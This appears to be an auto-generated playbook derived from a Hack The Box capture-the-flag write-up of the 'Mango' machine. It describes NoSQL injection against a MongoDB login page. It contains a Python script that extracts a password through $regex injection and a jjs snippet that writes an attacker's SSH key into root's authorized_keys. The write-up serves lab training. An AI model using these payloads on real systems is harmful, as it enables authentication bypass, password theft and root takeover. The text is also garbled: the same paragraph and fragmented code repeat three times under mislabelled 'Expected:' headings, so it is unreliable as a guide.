# MANGO | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95C8AAEC7A68B5BA`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Mango/kaosam-Mango.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Mango/kaosam-Mango.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: On port 80 there is nothing, on port 443 a simple search engine called Mango. If we go to add on /etc/hosts, staging-order.mango.htb (as shown by nmap) and connect via http to this address: We have a Login page. Analyzing the page, and above all “guessing” through the name of the machine, we can understand that this Login screen is based on MongoDB. So, I searched on Google how to inject towards this type of database, finding answers on the PayloadAllTheThings github repo: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection#mongodb- payloads Through Burp I tried to bypass authentication using the not equal operator: The answer is 302 Found

## Concept

Port scanning results: On port 80 there is nothing, on port 443 a simple search engine called Mango. If we go to add on /etc/hosts, staging-order.mango.htb (as shown by nmap) and connect via http to this address: We have a Login page. Analyzing the page, and above all “guessing” through the name of the machine, we can understand that this Login screen is based on MongoDB. So, I searched on Google how to inject towards this type of database, finding answers on the PayloadAllTheThings github repo: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection#mongodb- payloads Through Burp I tried to bypass authentication using the not equal operator: The answer is 302 Found

## Objective

Reproduce the documented solution for MANGO | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676
- https://www.hackthebox.eu/home/users/profile/149676 (command 2)
- https://www.hackthebox.eu/home/users/profile/149676 (command 3)

## Tools

nmap, burpsuite, python, file

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: On port 80 there is nothing, on port 443 a simple search engine called Mango. If we go to add on /etc/hosts, staging-order.mango.htb (as shown by nmap) and connect via http to this address: We have a Login page. Analyzing the page, and above all “guessing” through the name of the machine, we can understand that this Login screen is based on MongoDB. So, I searched on Google how to inject towards this type of database, finding answers on the PayloadAllTheThings github repo:

```python
import requests
```

**Expected:** urllib3.disable_warnings()
...
username="mango"
...
password=""
...
u="http://staging-order.mango.htb/"
...
headers={'content-type': 'application/x-www-form-urlencoded'}
...
while True:
...
for c in string.printable:
...
if c not in ['*','+','.','?','|','$','&']:
...
payload='username=%s&password[$regex]=^%s&login=login' %
(username, password + c)
...
r = requests.post(u, data = payload, headers = headers,
verify = False, allow_redirects = False)
...
if 'OK' in r.text or r.status_code == 302:
...
print("Found one more char : %s" % (password+c))
...
password += c
...
var fw=new FileWriter("/root/.ssh/authorized_keys");
...
fw.write("YOUR PUBLIC KEY");
...
fw.close();' | jjs

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 2)

Port scanning results: On port 80 there is nothing, on port 443 a simple search engine called Mango. If we go to add on /etc/hosts, staging-order.mango.htb (as shown by nmap) and connect via http to this address: We have a Login page. Analyzing the page, and above all “guessing” through the name of the machine, we can understand that this Login screen is based on MongoDB. So, I searched on Google how to inject towards this type of database, finding answers on the PayloadAllTheThings github repo:

```python
import urllib3
```

**Expected:** urllib3.disable_warnings()
...
username="mango"
...
password=""
...
u="http://staging-order.mango.htb/"
...
headers={'content-type': 'application/x-www-form-urlencoded'}
...
while True:
...
for c in string.printable:
...
if c not in ['*','+','.','?','|','$','&']:
...
payload='username=%s&password[$regex]=^%s&login=login' %
(username, password + c)
...
r = requests.post(u, data = payload, headers = headers,
verify = False, allow_redirects = False)
...
if 'OK' in r.text or r.status_code == 302:
...
print("Found one more char : %s" % (password+c))
...
password += c
...
var fw=new FileWriter("/root/.ssh/authorized_keys");
...
fw.write("YOUR PUBLIC KEY");
...
fw.close();' | jjs

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 3)

Port scanning results: On port 80 there is nothing, on port 443 a simple search engine called Mango. If we go to add on /etc/hosts, staging-order.mango.htb (as shown by nmap) and connect via http to this address: We have a Login page. Analyzing the page, and above all “guessing” through the name of the machine, we can understand that this Login screen is based on MongoDB. So, I searched on Google how to inject towards this type of database, finding answers on the PayloadAllTheThings github repo:

```python
import string
```

**Expected:** urllib3.disable_warnings()
...
username="mango"
...
password=""
...
u="http://staging-order.mango.htb/"
...
headers={'content-type': 'application/x-www-form-urlencoded'}
...
while True:
...
for c in string.printable:
...
if c not in ['*','+','.','?','|','$','&']:
...
payload='username=%s&password[$regex]=^%s&login=login' %
(username, password + c)
...
r = requests.post(u, data = payload, headers = headers,
verify = False, allow_redirects = False)
...
if 'OK' in r.text or r.status_code == 302:
...
print("Found one more char : %s" % (password+c))
...
password += c
...
var fw=new FileWriter("/root/.ssh/authorized_keys");
...
fw.write("YOUR PUBLIC KEY");
...
fw.close();' | jjs

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Mango/kaosam-Mango.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Mango/kaosam-Mango.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
